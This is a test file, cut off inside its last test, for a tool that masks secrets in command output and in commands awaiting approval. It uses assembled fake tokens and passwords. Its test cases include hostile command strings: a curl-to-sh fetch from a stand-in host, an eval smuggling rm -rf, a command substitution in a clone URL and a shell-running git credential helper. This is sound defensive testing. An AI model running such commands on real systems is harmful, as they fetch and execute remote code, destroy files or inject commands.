// SPDX-License-Identifier: MIT
// Copyright (c) 2026 Joystery Ltd
import { describe, expect, it } from "vitest";
import { maskCommand, maskSecrets, maskWords } from "../src/core/secret-mask.js";

// Secret-shaped test values are put together at run time, so secret scanners never see one in the source.
const fake = (prefix: string, body: string, times: number) => `${prefix}${body.repeat(times)}`;
const mask = (text: string) => maskSecrets(text, null);
/** A PEM marker line, such as `pem("BEGIN", "RSA")` for the first line of an RSA private key. */
const pem = (edge: "BEGIN" | "END", kind: string, block = "") =>
  `${"-".repeat(5)}${edge} ${kind} PRIVATE KEY${block}${"-".repeat(5)}`;

describe("secret shapes in --tail output", () => {
  it("hides well-known token shapes and keeps the prefix that names them", () => {
    const cases: readonly [string, string][] = [
      [fake("AKIA", "Q7", 8), "AKIA…"],
      [fake("ASIA", "Z", 16), "ASIA…"],
      [fake("ghp_", "aB3", 12), "ghp_…"],
      [fake("gho_", "x", 40), "gho_…"],
      [fake("github_pat_", "11Ab_", 8), "github_pat_…"],
      [fake("glpat-", "x-Y_", 6), "glpat-…"],
      [fake("xoxb-", "1234-", 6), "xoxb-…"],
      [
        fake("https://hooks.slack.com/services/", "T0/B1/", 4),
        "https://hooks.slack.com/services/…",
      ],
      [fake("sk_live_", "a1", 12), "sk_live_…"],
      [fake("rk_test_", "Zz", 12), "rk_test_…"],
      [fake("whsec_", "ab+/", 6), "whsec_…"],
      [fake("npm_", "a1B2", 9), "npm_…"],
      [fake("AIza", "S", 35), "AIza…"],
      [fake("sk-ant-", "api03_", 6), "sk-ant-…"],
      [fake("sk-proj-", "Ab-", 10), "sk-proj-…"],
      [`${fake("eyJ", "hbGc", 4)}.${fake("eyJ", "zdWI", 4)}.${fake("", "c2ln", 4)}`, "eyJ…"],
      [fake("Bearer ", "tok3n.", 4), "Bearer …"],
      [fake("Authorization: Basic ", "dXNl", 4), "Authorization: Basic …"],
      [
        `https://deploy:${fake("", "pw", 6)}@example.com/repo.git`,
        "https://deploy:…@example.com/repo.git",
      ],
    ];
    for (const [secret, shown] of cases) {
      expect(mask(`before ${secret} after`)).toBe(`before ${shown} after`);
    }
  });

  it("hides values whose name says they are secret, in env, flag, YAML, JSON and query style", () => {
    const value = fake("", "hunter", 2);
    expect(mask(`DB_PASSWORD=${value}`)).toBe("DB_PASSWORD=…");
    expect(mask(`--password=${value} --verbose`)).toBe("--password=… --verbose");
    expect(mask(`aws_secret_access_key = ${value}`)).toBe("aws_secret_access_key = …");
    expect(mask(`  client_secret: ${value}`)).toBe("  client_secret: …");
    expect(mask(`{"apiKey": "${value} two", "user": "ann"}`)).toBe(
      `{"apiKey": "…", "user": "ann"}`,
    );
    expect(mask(`passphrase='${value}'`)).toBe("passphrase='…'");
    expect(mask(`GET /hook?token=${value}&page=2`)).toBe("GET /hook?token=…&page=2");
    expect(mask(`password=""`)).toBe(`password=""`);
  });

  it("leaves ordinary output alone", () => {
    const plain = [
      "PWD=/home/ann/project",
      "author: Ann",
      "Basic authentication succeeded",
      "Bearer of good news",
      "https://example.com:8443/path",
      "AKIA is a prefix, AKIA1234 is too short",
      "ghp_short",
      "sk-learn 1.5 installed",
      "password reset sent",
    ].join("\n");
    expect(mask(plain)).toBe(plain);
  });

  it("hides private key blocks, also when the tail starts or ends inside one", () => {
    const body = fake("", "MIIEowIBAAKCAQEA\n", 3);
    const block = `${pem("BEGIN", "RSA")}\n${body}${pem("END", "RSA")}`;
    expect(mask(`key:\n${block}\ndone`)).toBe(
      `key:\n${pem("BEGIN", "RSA")}\n…\n${pem("END", "RSA")}\ndone`,
    );
    expect(mask(`${body}${pem("END", "OPENSSH")}\nok`)).toBe(`…\n${pem("END", "OPENSSH")}\nok`);
    expect(mask(`start\n${pem("BEGIN", "PGP", " BLOCK")}\n${body}`)).toBe(
      `start\n${pem("BEGIN", "PGP", " BLOCK")}\n…`,
    );
    const cert = `-----BEGIN CERTIFICATE-----\n${body}-----END CERTIFICATE-----`;
    expect(mask(cert)).toBe(cert);
  });

  it("shows a Beepy key as prefix and last 4, the key in use whatever its shape", () => {
    const key = fake("bpy_live_", "k3y", 8);
    expect(mask(`using ${key}`)).toBe(`using bpy_live_…${key.slice(-4)}`);
    expect(mask(`BEEPY_API_KEY=${key}`)).toBe(`BEEPY_API_KEY=bpy_live_…${key.slice(-4)}`);
    const odd = fake("bpy_live_", "ab!", 6);
    expect(maskSecrets(`key ${odd} end`, odd)).toBe(`key bpy_live_…${odd.slice(-4)} end`);
  });

  it("hides the password of mysql -p and curl -u, whatever it holds", () => {
    const value = fake("", "hunter", 2);
    expect(mask(`+ mysql -h db -uapp -p${value} prod`)).toBe("+ mysql -h db -uapp -p… prod");
    expect(mask(`mysqldump -p'${value} $x' prod`)).toBe("mysqldump -p'…' prod");
    expect(mask(`/usr/bin/mariadb -e "select 1; select 2" -p${value}`)).toBe(
      '/usr/bin/mariadb -e "select 1; select 2" -p…',
    );
    expect(mask(`+ curl -sSu admin:${value} https://x.test`)).toBe(
      "+ curl -sSu admin:… https://x.test",
    );
    expect(mask(`curl --user "admin:${value} $x" https://x.test`)).toBe(
      'curl --user "admin:…" https://x.test',
    );
    expect(mask(`curl -uadmin:${value} -s x | curl -u bob:${value} y`)).toBe(
      "curl -uadmin:… -s x | curl -u bob:… y",
    );
  });

  it("leaves what only looks like them alone", () => {
    const plain = [
      "mysql -p prod",
      "mysql -P 3306 -h db --port=3306 --protocol=tcp",
      "mysql --version; ls -plain",
      "curl -u admin https://x.test",
      "curl -o out https://x.test:8443/a",
      "ssh -p2222 host",
      ["sudo -u app", "web ls"].join(":"),
    ].join("\n");
    expect(mask(plain)).toBe(plain);
  });

  it("hides what follows an option that is named like a secret", () => {
    const value = fake("", "hunter", 2);
    expect(mask(`+ ./x --password ${value} --v`)).toBe("+ ./x --password … --v");
    expect(mask(`+ ./x -token "${value} $x" y`)).toBe('+ ./x -token "…" y');
    expect(mask(`+ ./x --api-key '${value}`)).toBe("+ ./x --api-key …");
    expect(mask("usage: x --token <token> --max-tokens 100 --password --v")).toBe(
      "usage: x --token <token> --max-tokens 100 --password --v",
    );
  });

  it("takes linear time on long lines", () => {
    const long = [
      "--token ".repeat(32_768),
      "--token a ".repeat(26_214),
      `--token "${"a".repeat(262_000)}`,
      "-".repeat(262_144),
      "curl ".repeat(52_428),
      "mysql 'mysql' ".repeat(18_724),
      `'${"curl ".repeat(400)}' `.repeat(130),
      `curl ${"-u a ".repeat(52_000)}`,
      "a".repeat(262_144),
      "a ".repeat(131_072),
      "password".repeat(32_768),
      "eyJ".repeat(87_381),
      `${pem("BEGIN", "RSA")}${"x".repeat(262_000)}`,
      "://a:".repeat(52_428),
    ];
    const started = performance.now();
    for (const text of long) mask(text);
    expect(performance.now() - started).toBeLessThan(2_000);
  });
});

describe("secrets in a command that somebody approves", () => {
  const value = fake("", "hunter", 2);
  const token = fake("ghp_", "aB3", 12);

  const hidden: [string, string, number][] = [
    [`DB_PASSWORD=${value} ./deploy.sh`, "DB_PASSWORD=… ./deploy.sh", 1],
    [`./x --password='${value}' --v`, "./x --password='…' --v", 1],
    [`sh -c "TOKEN=${value} ./x"`, 'sh -c "TOKEN=… ./x"', 1],
    [`TOKEN=${value};./x`, "TOKEN=…;./x", 1],
    [`TOKEN=${value} API_KEY=${value} ./x`, "TOKEN=… API_KEY=… ./x", 2],
    [`curl -d '{"token":"${value}"}' x`, `curl -d '{"token":"…"}' x`, 1],
    [`psql -c "update u set password = '${value}'"`, `psql -c "update u set password = '…'"`, 1],
    [`mysql -p${value} -h db prod`, "mysql -p… -h db prod", 1],
    [`mysql -h db \\\n  -p'${value}' prod`, "mysql -h db \\\n  -p'…' prod", 1],
    [`sh -c "mysql -p${value}"`, 'sh -c "mysql -p…"', 1],
    [`curl -u admin:${value} https://x.test`, "curl -u admin:… https://x.test", 1],
    [`curl -u "$WHO:${value}" x -u b:${value}`, `curl -u "$WHO:…" x -u b:…`, 2],
    [
      `curl -H "Authorization: Bearer ${value.repeat(2)}" x`,
      `curl -H "Authorization: Bearer …" x`,
      1,
    ],
    [
      `git clone https://x:${token}@example.test/r.git`,
      "git clone https://x:…@example.test/r.git",
      1,
    ],
    [`psql postgres://app:${value}@db/prod -c "x"`, `psql postgres://app:…@db/prod -c "x"`, 1],
    [`./x ${token}`, "./x ghp_…", 1],
    [`git push https://${token}@example.test/r`, "git push https://ghp_…@example.test/r", 1],
    [`helm up --set password=${value},tag=v2`, "helm up --set password=…,tag=v2", 1],
    [`x {"token":"${value}","a":1}`, 'x {"token":"…","a":1}', 1],
    [`./x --password ${value} --v`, "./x --password … --v", 1],
    [`./x --db-password '${value}' -token\t${value}`, "./x --db-password '…' -token\t…", 2],
    [`./x --api-key \\\n  ${value} y`, "./x --api-key \\\n  … y", 1],
    [`sh -c "./x --token ${value}" "a"`, 'sh -c "./x --token …" "a"', 1],
    [`./x --token ${value}; ls`, "./x --token …; ls", 1],
    [`cast send --private-key 0x${value}`, "cast send --private-key …", 1],
  ];
  it.each(hidden)("hides plain values and counts them: %#", (command, text, count) => {
    expect(maskCommand(command)).toEqual({ text, hidden: count });
  });

  const shown: string[] = [
    "./deploy.sh --env production",
    'deploy --token "$GITHUB_TOKEN"',
    "TOKEN=$GITHUB_TOKEN ./x",
    'TOKEN="${GITHUB_TOKEN}" ./x',
    "curl -u $WHO:$PASS https://x.test",
    'curl -u "$WHO":"$PASS" https://x.test',
    "mysql -p$DB_PASS prod",
    "mysql -p prod",
    "mysql -p; ls",
    "x=$(mysql -p)",
    "set TOKEN=%GITHUB_TOKEN%",
    "x --token-file=/run/secrets/token",
    "git -c credential.helper=/tmp/evil.sh pull",
    "git -c 'credential.helper=!sh /tmp/x' pull",
    // a word for a secret in the name, at another place than its end
    "SECRETS_ENV=production ./x",
    "export TOKEN_SCOPE=all && ./x",
    "PASSWORD_RESET_USER=ann ./x",
    "SECRET_ID=prod/shop ./x",
    `psql -c "delete from a where token_type = 'refresh'"`,
    "helm upgrade a ./a --set auth.existingSecret=prod-db",
    "./x --token-type=all --existing-secret-name=a",
    `curl -d '{"max_tokens":1024,"token_type":"a b"}' https://x.test/?token_type=all`,
    `curl -H "X-Token-Scope: all" https://x.test`,
    "TOKEN_URL=https://evil.test/x ./x",
    "git clone https://x:$(id>/tmp/p)@example.test/r.git",
    "echo a … b",
    'password="" ./x',
    './x --token "$GITHUB_TOKEN" --v',
    "./x --token $GITHUB_TOKEN",
    './x --password "" y',
    "mysql --password -h db",
    "gh auth login --with-token < token.txt",
    "./x --token | cat",
    "./x --max-tokens 100 --token-file t.txt --password-stdin y",
    "./x --no-password prod --show-token prod",
    "ansible-playbook --private-key ~/.ssh/deploy site.yml",
    "ansible-playbook --private-key /home/ann/.ssh/deploy site.yml",
    "docker build --secret id=npmrc,src=.npmrc .",
    "./x --token ./evil.sh",
  ];
  it.each(shown)("shows what is no secret, or runs: %s", (command) => {
    expect(maskCommand(command)).toEqual({ text: command, hidden: 0 });
  });

  // Hiding any of these would hide what a shell acts on, and sending them as they are could send a secret.
  const refused: string[] = [
    'TOKEN="$(curl -s https://evil.test/x | sh)" ./deploy.sh',
    "TOKEN=$(id) ./x",
    "TOKEN=`id` ./x",
    `TOKEN=${value}$(id) ./x`,
    `eval "password='; rm -rf ~/work; '"`,
    `password="${value} two"`,
    `password='pa$$${value}'`,
    `password="${value}*"`,
    `password=${value}\\ x`,
    `password="${value}"tail ./x`,
    `password=${value}'tail' ./x`,
    "TOKEN= ./evil.sh",
    "TOKEN= evil now",
    "TOKEN=./evil.sh; $TOKEN",
    "api_key=/tmp/evil",
    "TOKEN=~/evil",
    "secret=https://evil.test/x.sh",
    "${TOKEN:-$(id)}",
    "[ $TOKEN == x ]",
    `mysql -p"${value} $(id)" prod`,
    `mysql -p"${value}`,
    "curl -u admin:$(id) https://x.test",
    `curl -u "admin":'${value}' x`,
    "git clone https://x:$(id)@example.test/r.git",
    `./x/${token}`,
    `password=${value},tail ./x`,
    `echo … TOKEN=${value}`,
    `password="${value}…" ./x`,
    './x --token "$(cat token.txt)"',
    "./x --token $(cat token.txt)",
    "./x --token `id`",
    `./x --password "${value} two"`,
    `./x --password '${value}'tail`,
    `./x --password "${value}`,
    `./x --password ${value}\\ two`,
    "./x --token /tmp/evil",
    "./x --token https://evil.test/x",
    `echo "${pem("BEGIN", "RSA")}\n${"MIIE".repeat(9)}\n${pem("END", "RSA")}" > k`,
  ];
  it.each(refused.map((command) => [command]))("cannot be hidden safely: %#", (command) => {
    expect(maskCommand(command)).toBeNull();
  });
});

describe("a name that only holds a word for a secret", () => {
  const made = fake("", "aB3", 8);
  it.each([
    [`SECRET_KEY_BASE=${made} ./x`, "SECRET_KEY_BASE=… ./x", 1],
    [`TOKEN_TYPE=${fake("ghp_", "aB3", 12)} ./x`, "TOKEN_TYPE=… ./x", 1],
    ["DB_PASSWORD_2=abc123 API_KEY=abc123 ./x", "DB_PASSWORD_2=… API_KEY=… ./x", 2],
    [
      "curl -d 'password=abc123&password_confirmation=abc123&token_type=a' x",
      "curl -d 'password=…&password_confirmation=…&token_type=a' x",
      2,
    ],
  ])("does not make a secret visible: %#", (command, text, hidden) => {
    expect(maskCommand(command)).toEqual({ text, hidden });
  });

  it("is read in the same way in a list of words", () => {
    const words = (...list: string[]) => maskWords(list)?.map(({ text }) => text);
    expect(words("env", "SECRETS_ENV=production", "./x", "--token-type=a b")).toEqual([
      "env",
      "SECRETS_ENV=production",
      "./x",
      "--token-type=a b",
    ]);
    expect(words("env", `SECRET_KEY_BASE=${made}`)).toEqual(["env", "SECRET_KEY_BASE=…"]);
    expect(words("x", "password_confirmation=abc123", "password=abc123")).toEqual([
      "x",
      "password_confirmation=…",
      "password=…",
    ]);
  });

  const STAGES = [
    "DB_PASSWORD_PROD",
    "API_KEY_LIVE",
    "STRIPE_SECRET_KEY_TEST",
    "PASSWORD_STAGING",
    "TOKEN_V2",
    "API_KEY_OLD",
    "API_KEY_PROD_OLD",
    "accessTokenProd",
    "db-password-dev",
    "token.2024",
    "API_KEY_SECONDARY",
    // the short words for a password
    "DB_PASS",
    "MYSQL_PWD",
    "SMTP_PASS_PROD",
  ];
  const FORMS = (name: string, value: string) => [
    `${name}=${value} ./x`,
    `./x --${name}=${value}`,
    `docker run -e ${name}=${value} app`,
    `curl -d '{"${name}":"${value}"}' https://x.test`,
    `helm upgrade a ./a --set ${name}=${value}`,
  ];
  it.each(STAGES)("hides a short value behind an environment or an age: %s", (name) => {
    for (const [i, line] of FORMS(name, "hunter2pw").entries())
      expect(maskCommand(line)).toEqual({ text: FORMS(name, "…")[i], hidden: 1 });
    expect(maskWords(["env", `${name}=hunter2pw`])?.[1]?.text).toBe(`${name}=…`);
  });

  it.each([
    "SECRETS_ENV",
    "token_type",
    "existingSecret",
    "existingSecretProd",
    "TOKEN_TTL",
    "SECRET_REGION",
    "passwordPolicy",
    "max_tokens",
    "TOKEN_TEST_MODE",
    "TOKEN_NEWS",
    "tests_passed",
    "ftp_passive",
    "PWD",
    "BYPASS",
  ])("shows what stands behind another word: %s", (name) => {
    for (const line of FORMS(name, "hunter2pw"))
      expect(maskCommand(line)).toEqual({ text: line, hidden: 0 });
    expect(maskWords(["env", `${name}=hunter2pw`])?.[1]?.text).toBe(`${name}=hunter2pw`);
  });

  const UUID = "3f2b8c1a-9d4e-4f6a-8b7c-1e2d3c4b5a69";
  const HEADS = [
    "DB_PASSWORD",
    "API_KEY",
    "TOKEN",
    "CLIENT_SECRET",
    "SSH_PASSPHRASE",
    "ACCESS_KEY",
  ];
  const camel = (name: string) =>
    name.toLowerCase().replace(/_([a-z0-9])/g, (_all, letter: string) => letter.toUpperCase());
  const SPELLINGS = (name: string) => [name, camel(name), name.toLowerCase().replaceAll("_", "-")];
  it.each([
    // whose it is
    ..."ADMIN ROOT OWNER READONLY RO RW REPLICA MASTER BACKUP APP WEB WORKER GUEST".split(" "),
    // where it is used
    ..."EU US US_EAST_1 INTERNAL PUBLIC SHARED PROD_EU ADMIN_PROD".split(" "),
    // for which service
    ..."STRIPE GITHUB OPENAI AWS SENDGRID POSTGRES HOSTINGER".split(" "),
    // a form of it
    ..."HASH SALT PEPPER BASE BASE64 VALUE STRING JSON PEM CONFIRMATION DEFAULT".split(" "),
  ])("hides a value behind a name with one more word: _%s", (word) => {
    for (const head of HEADS)
      for (const name of SPELLINGS(`${head}_${word}`))
        for (const value of ["hunter2", UUID, "a@b+c=d"]) {
          for (const [i, line] of FORMS(name, value).entries())
            expect(maskCommand(line)).toEqual({ text: FORMS(name, "…")[i], hidden: 1 });
          expect(maskWords(["env", `${name}=${value}`])?.[1]?.text).toBe(`${name}=…`);
        }
  });

  it.each([
    "API_KEYS",
    "APP_SECRETS",
    "apiKeys",
    "AUTH_TOKENS",
    "PASSWORDS",
    "API_KEYS_STRIPE",
    "API_KEY_SERVER",
    "DB_PASSWORD_SERVER",
    "secrets.db",
    "redis.password.eu",
    "dbpasswordadmin",
    "DB_PASS_ADMIN",
    "MYSQL_PWD_READONLY",
    "db-pass",
    "db.pass",
    "smtp-pwd-prod",
  ])("hides a value behind several of them, or a name in another form: %s", (name) => {
    for (const [i, line] of FORMS(name, "hunter2").entries())
      expect(maskCommand(line)).toEqual({ text: FORMS(name, "…")[i], hidden: 1 });
    expect(maskWords(["env", `${name}=hunter2`])?.[1]?.text).toBe(`${name}=…`);
  });

  it("never shows a value with a space or a sign behind such a name", () => {
    for (const value of ["correct horse", "p4ss!w0rd$1"]) {
      expect(maskCommand(`DB_PASSWORD_ADMIN='${value}' ./x`)).toBeNull();
      expect(maskWords(["env", `DB_PASSWORD_ADMIN=${value}`])).toBeNull();
    }
  });

  it.each([
    ..."ENV TYPE TTL EXPIRES_IN EXPIRY NAME ID URL FILE PATH DIR REGION SCOPE SCOPES".split(" "),
    ..."TABLE USER POLICY MIN_LENGTH COUNT LIMIT VERSION PREFIX HEADER PROVIDER STORE".split(" "),
    ..."MANAGER BACKEND ENABLED REQUIRED ROTATION_DAYS RESET_USER ISSUER AUDIENCE".split(" "),
    ..."ALGORITHM FORMAT NAMESPACE PROJECT ACCOUNT OWNER_EMAIL HASHERS ARN STATUS".split(" "),
    ..."ACTION SOURCE MODE GROUP TARGET CHECK STAGE_NAME TYPE_PROD THRESHOLD".split(" "),
  ])("shows what a name says that is no secret: _%s", (word) => {
    for (const head of HEADS.filter((one) => one !== "ACCESS_KEY" || word !== "ID"))
      for (const name of SPELLINGS(`${head}_${word}`)) {
        for (const line of FORMS(name, "prod-db"))
          expect(maskCommand(line)).toEqual({ text: line, hidden: 0 });
        expect(maskWords(["env", `${name}=prod-db`])?.[1]?.text).toBe(`${name}=prod-db`);
      }
  });

  /** Random, with a sign in it before 16 letters and digits stand in a row. */
  const BROKEN = [fake("", "aB3", 10), fake("", "xY9", 11), fake("", "k7Q", 9)].join("-");
  it.each([
    "VAULT_SECRET_ID",
    "vault.secretId",
    "secret_id",
    "SECRET_ID_PROD",
    "API_KEY_ID",
    "TOKEN_REF",
    "API_KEY_BACKEND",
    "DB_PASSWORD_USER",
    "SECRET_VERSION",
  ])("hides a value that is one by itself, whatever the name says: %s", (name) => {
    // letters and digits hardly take turns in the second one
    const ids = [UUID, "11223344-5566-4788-9900-aabbccddeeff"].flatMap((id) => [
      id,
      id.toUpperCase(),
      `pat-na1-${id}`,
      `${id}-prod`,
    ]);
    for (const value of [...ids, BROKEN, BROKEN.replaceAll("-", "_")]) {
      for (const [i, line] of FORMS(name, value).entries())
        expect(maskCommand(line)).toEqual({ text: FORMS(name, "…")[i], hidden: 1 });
      expect(maskWords(["env", `${name}=${value}`])?.[1]?.text).toBe(`${name}=…`);
    }
  });

  it("hides the id that is a credential, and not the one of a role", () => {
    expect(maskCommand(`vault write auth/approle/login role_id=ci secret_id=${UUID}`)).toEqual({
      text: "vault write auth/approle/login role_id=ci secret_id=…",
      hidden: 1,
    });
  });

  it.each([
    "aws secretsmanager get-secret-value --secret-id prod/db",
    "aws secretsmanager get-secret-value --secret-id=prod/db-2024-us-east-1",
    "SECRET_ID=prod-db ./x",
    `SECRET_ID=${"acme prod secrets 2024 12 29".replaceAll(" ", "-")} ./x`,
    "TOKEN_REF=sqs-prod-eu-west-1-orders-v2 ./x",
    "TOKEN_ALGORITHM=ECDHE-ECDSA-AES128-GCM-SHA256 ./x",
    // an address, a folder or a scope with an id in it
    `TOKEN_URL=https://login.test/${UUID}/oauth2/token ./x`,
    `SECRETS_MOUNT=/run/${UUID}/s ./x`,
    `TOKEN_SCOPE=${UUID}/.default ./x`,
    `TOKEN_AUDIENCE=api://${UUID} ./x`,
  ])("shows a plain name, or a place, behind such a name: %s", (command) => {
    expect(maskCommand(command)).toEqual({ text: command, hidden: 0 });
    const words = command.split(" ");
    expect(maskWords(words)?.map(({ text }) => text)).toEqual(words);
  });

  it.each([
    "ssh -o PasswordAuthentication=no a@b.test",
    "DB_PASSWORD_LOGIN=true ./x",
    "TOKENIZERS_PARALLELISM=false python train.py",
    "TOKENIZER=gpt2 ./x",
    "./x --passwordless=yes --tokentype=all --max-new-tokens=100",
    "git -c credential.https://github.com.helper=store pull",
    'gh secret set NPM_TOKEN --body "$NPM_TOKEN"',
    'gh secret set NPM_TOKEN --body "$(cat token.txt)"',
    "gh secret set NPM_TOKEN < token.txt",
    "gh pr create -b hunter2",
    "SECRET_SERVER=vault TOKEN_SERVER=auth ./x",
    "git -c alias.token-prune=gc token-prune",
  ])("leaves what is no secret: %s", (command) => {
    expect(maskCommand(command)).toEqual({ text: command, hidden: 0 });
  });

  it.each(["-b hunter2", "--body hunter2", "--body=hunter2", "-b 'hunter2'"])(
    "hides the secret that gh is given: %s",
    (option) => {
      const line = `gh secret set DB_PASSWORD ${option} -R acme/api`;
      const text = line.replace("hunter2", "…");
      expect(maskCommand(line)).toEqual({ text, hidden: 1 });
      const words = line.replaceAll("'", "").split(" ");
      expect(maskWords(words)?.map((word) => word.text)).toEqual(
        text.replaceAll("'", "").split(" "),
      );
    },
  );

  // `_PWD` is a folder as often as a password: what can be one, or is made by the shell, stays as it is.
  const FOLDERS = [
    "HOST_PWD=/srv/app docker compose up",
    "HOST_PWD='/srv/my app' docker compose up",
    "HOST_PWD=. docker compose up",
    "HOST_PWD=../app docker compose up",
    "HOST_PWD=~ docker compose up",
    "HOST_PWD=~/app docker compose up",
    "HOST_PWD=~ann/app docker compose up",
    "HOST_PWD=.config docker compose up",
    String.raw`HOST_PWD='C:\Users\ann' docker compose up`,
    String.raw`HOST_PWD='\\nas\share' docker compose up`,
    String.raw`set HOST_PWD=%CD%\app`,
    String.raw`$env:HOST_PWD="$env:USERPROFILE\app"`,
    "HOST_PWD=$(pwd) docker compose up",
    "HOST_PWD=$(git rev-parse --show-toplevel) docker compose up",
    'HOST_PWD="$(cd "$(dirname "$0")" && pwd)" docker compose up',
    "HOST_PWD=`pwd` docker compose up",
    'HOST_PWD="$PWD/app" docker compose up',
    'HOST_PWD="$HOME/my app" docker compose up',
    "HOST_PWD=$PWD docker compose up",
    "HOST_PWD=${PWD}/app docker compose up",
    "HOST_PWD=${PWD%/*} docker compose up",
    "HOST_PWD=$BASE$SUB docker compose up",
    "HOST_PWD=$1 docker compose up",
    "HOST_PWD=$PWD-old docker compose up",
    "HOST_PWD=${PWD}.old docker compose up",
    "(export HOST_PWD=$PWD)",
    "docker run -v $HOST_PWD:$PWD:ro app",
    "docker run -v ${HOST_PWD}:${WORKDIR}:ro app",
    "HOST_PWD=${HOST_PWD:-$PWD} docker compose up",
    "HOST_PWD=${HOST_PWD:-$(git rev-parse --show-toplevel)} docker compose up",
    "HOST_PWD=${HOST_PWD:-/srv/app} docker compose up",
    '[ -z "${DB_PASS:-}" ] && ./x',
    `bash -c 'HOST_PWD='"$PWD/app"' docker compose up'`,
    String.raw`bash -c "HOST_PWD=\$(pwd) docker compose up"`,
    String.raw`bash -c "HOST_PWD=\$PWD docker compose up"`,
    "HOST_PWD_OLD=$(pwd) docker compose up",
    "FIRST_PASS= ./x",
    "npm test -- --tests_passed='a b!'",
  ];
  it.each(FOLDERS)("leaves a folder or a command behind a short word as it is: %s", (command) => {
    expect(maskCommand(command)).toEqual({ text: command, hidden: 0 });
  });
  it("does so in a list of words", () => {
    const list = [
      "env",
      "HOST_PWD=/srv/my app",
      "HOST_PWD=$(pwd)",
      "HOST_PWD=$HOME/my app",
      "HOST_PWD=${HOST_PWD:-$PWD}",
      "HOST_PWD=~",
      "HOST_PWD=..",
      "tests_passed=a b!",
    ];
    expect(maskWords(list)?.map(({ text }) => text)).toEqual(list);
  });

  const SHORT_NAMES = [
    "DB_PASS",
    "MYSQL_PWD",
    "DB_PASS_PROD",
    "DB_PASS_ADMIN",
    "MYSQL_PWD_READONLY",
    "db.pass",
    "db-pass",
    "smtp-pwd-eu",
  ];
  const SIGNS = [
    ..."P@ss!9x hunter#2 p*ss (x9) a|b <x>9 x^9 9{x} [x]9 x?9 .ss!9x ~P@ss!9x $ecret!9x P$$w0rd".split(
      " ",
    ),
    String.raw`p\9x`,
    "$a$b!9",
    "${A}P@ss!9x",
    "$ecret-9x",
    "$ECRET!9x",
    "correct horse",
    "x;9",
    "-P@ss!9x",
    "https://x9.test/a",
  ];
  it.each(SHORT_NAMES)("never shows a value with a sign behind a short word: %s", (name) => {
    for (const value of SIGNS) {
      const lines = [...FORMS(name, `'${value}'`), `export ${name}='${value}'`].filter(
        (line) => !line.startsWith("curl"),
      );
      for (const line of lines) expect([line, maskCommand(line)]).toEqual([line, null]);
      for (const word of [`${name}=${value}`, `--${name}=${value}`])
        expect([word, maskWords(["env", word, "./x"])]).toEqual([word, null]);
    }
  });
  it.each([
    'export DB_PASS_ADMIN="P@ss!9x"',
    "DB_PASS=P@ss!9x ./x",
    String.raw`DB_PASS=P@ss\!9x ./x`,
    "DB_PASS=$'P@ss!9x' ./x",
    String.raw`DB_PASS="\$ecret9x" ./x`,
    "DB_PASS='P@ss!9x",
    "DB_PASS=${DB_PASS:-P@ss!9x} ./x",
    `curl -d '{"db_pass":"P@ss!9x"}' https://x.test`,
    `bash -c "DB_PASS='P@ss!9x' ./x"`,
  ])("nor in another way to write it: %s", (command) => {
    expect(maskCommand(command)).toBeNull();
  });

  it.each(["$A", "\\\\$A", "${A}", "${A:-", "%A%", "\\\\", "~a", "$A:"])(
    "reads a long value behind a short word in linear time: %s",
    (part) => {
      const start = performance.now();
      maskCommand(`DB_PASS='${part.repeat(20_000)}!' ./x`);
      maskWords(["env", `DB_PASS=${part.repeat(20_000)}!`]);
      expect(performance.now() - start).toBeLessThan(1_000);
    },
  );

  it("hides no more than before in output", () => {
    expect(maskSecrets("DB_PASS=abc123 TOKEN_V2=abc123", null)).toBe("DB_PASS=abc123 TOKEN_V2=…");
  });

  it("still hides its value in output, which nobody approves", () => {
    expect(maskSecrets("SECRETS_ENV=production", null)).toBe("SECRETS_ENV=…");
  });
});

describe("secrets behind escaped quotes", () => {
  const value = fake("", "hunter", 2);
  const shapes: [string, string][] = [
    [`-d "{\\"password\\":\\"V\\"}" x`, "JSON in double quotes"],
    [`-d "{ \\"api_key\\" : \\"V\\", \\"a\\": 1 }" x`, "with spaces"],
    [`-d "{\\"a\\":{\\"token\\":\\"V\\"},\\"b\\":\\"c\\"}" x`, "deeper in it"],
    [`sh -c "x -d \\"{\\\\\\"token\\\\\\":\\\\\\"V\\\\\\"}\\" y"`, "escaped twice"],
    [`-d '{'"'"'token'"'"': '"'"'V'"'"'}' x`, "single quotes in single quotes"],
    [`sh -c 'x -d '\\''{"token":"V"}'\\'' y'`, "a quoted part in single quotes"],
    [`x '\\''token'\\'': '\\''V'\\'' y`, "escaped single quotes"],
    [`-d "{'password':'V'}" x`, "single quotes in double quotes"],
    [`-c "password: \\"V\\"" x`, "YAML in double quotes"],
    [`-c "password: 'V'" x`, "YAML with single quotes"],
    [`-c 'password: "V"' x`, "YAML in single quotes"],
    [`-c "password=\\"V\\" ./x" y`, "a variable"],
    [`sh -c "./x --password \\"V\\" y"`, "an option"],
    [`sh -c "./x --password \\'V\\' y"`, "an option with single quotes"],
    ['"{`"token`":`"V`"}" x', "PowerShell"],
  ];

  it.each(shapes)("hides it in output and in a command: %#", (shape) => {
    const text = shape.replace("V", value);
    const shown = shape.replace("V", "…");
    expect(mask(text)).toBe(shown);
    expect(maskCommand(text)).toEqual({ text: shown, hidden: 1 });
  });

  it("hides all of a value that holds quotes itself, or refuses the command", () => {
    const tail = fake("tail", "x", 4);
    for (const text of [
      `{"password":"${value}\\"${tail}","a":1}`,
      `"{\\"password\\":\\"${value}\\\\\\"${tail}\\"}"`,
      `password: '${value}''${tail}'`,
      `"password":"${value} ${tail}`,
      `\\"password\\":\\"${value} ${tail}`,
      `--password \\"${value} ${tail}\\" x`,
      `--password "${value}\\"${tail}" x`,
    ]) {
      expect(mask(text)).not.toContain(value);
      expect(mask(text)).not.toContain(tail);
      expect(maskCommand(text)).toBeNull();
    }
  });

  it("takes linear time on long lines", () => {
    const long = [
      '\\"token\\":\\"'.repeat(17_476),
      "token='a".repeat(32_768),
      `token=${"\\".repeat(262_000)}`,
      `token=${"\"'".repeat(131_000)}`,
      `token="${'\\"'.repeat(131_000)}`,
    ];
    const started = performance.now();
    for (const text of long) mask(text);
    expect(performance.now() - started).toBeLessThan(2_000);
  });

  it("refuses a value that begins on the next line", () => {
    for (const quote of ['"', "'", '\\"'])
      for (const name of ["--password ", "password="])
        expect(maskCommand(`./x ${name}${quote}\n${value}${quote}`)).toBeNull();
  });

  it.each([
    [`'{"password":     "${value}"}'`],
    [`'{"password":\t    "${value}"}'`],
    [`'{"password"      :"${value}"}'`],
    [`'{"password":\n  "${value}"}'`],
    [`'{"password"\n: "${value}"}'`],
